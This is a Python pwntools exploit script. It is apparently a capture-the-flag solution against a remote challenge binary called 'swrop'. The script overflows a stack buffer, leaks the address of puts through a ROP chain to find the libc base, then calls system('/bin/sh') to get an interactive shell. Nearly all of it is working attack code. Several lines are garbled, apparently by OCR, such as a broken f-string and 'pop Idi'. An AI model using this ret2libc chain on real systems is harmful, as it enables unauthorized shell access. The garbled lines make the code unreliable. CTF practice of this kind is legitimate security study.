from pwn import *

host = "6447.lol"
port = "7004"
local = "./swrop"

# p = remote(host, port)
# p = process(local)

libc_file = "/lib/x86_64-linux-gnu/libc.so.6"
remote_libc = "libc6_2.39-0ubuntu8.6_amd64.so"
elf= ELF(local)
libc = ELF(remote_libc)
rop = ROP(remote_libc)

def fuckmylite():
	#p = gdb. debug(BINARY, "b main\nc\nb *vulnerable_function+35")
	# p = remote (host, p) if args. REMOTE else ex.process()
	p = remote(host, port)
	# p = process (BINARY)
	elf = ELF(local)

	payload = b'a'*0x88
	payload += p64(0x00000000004011da)
	payload += p64(puts:=elf.got['puts'])*2
	payload += p64(elf.plt['puts'])
	payload += p64(elf.sym['vulnerable_function'])
	# we need a second function
	log.info(f"{puts=: x}")
	log.info(payload.hex())

	# payload += p64(0x00000000004011da) # 0x00000000004011da: pop Idi; nop; pop rbp; ret;
	# payload += p64(elf.plt[' puts'])*7
	# pause ()

	p.sendlineafter(b'?', payload)
	p.recvline()
	puts_leak = u64(p.recvuntil(b'\n', drop=True).ljust(8, b'\0'))
	log.info(f"puts = Oxiputs_leak:x]")
	libc.address = puts_leak - libc.sym['puts']
	# same payload as ret2libc
	payload = b'a'*0x88
	payload += p64(libc.address + 0x10f78b) # 0x000000000010f78b: pop rdi; ret;
	payload+= p64(next(libc.search(b'/bin/sh')))
	#payload +=p64 (libc.address+0x11255a) # 0x000000000011255a: ret;
	payload += p64 (libc.sym['system'])
	p.sendline(payload)
	#log.wain(p.pol1(block=True))
	p. interactive()

fuckmylite()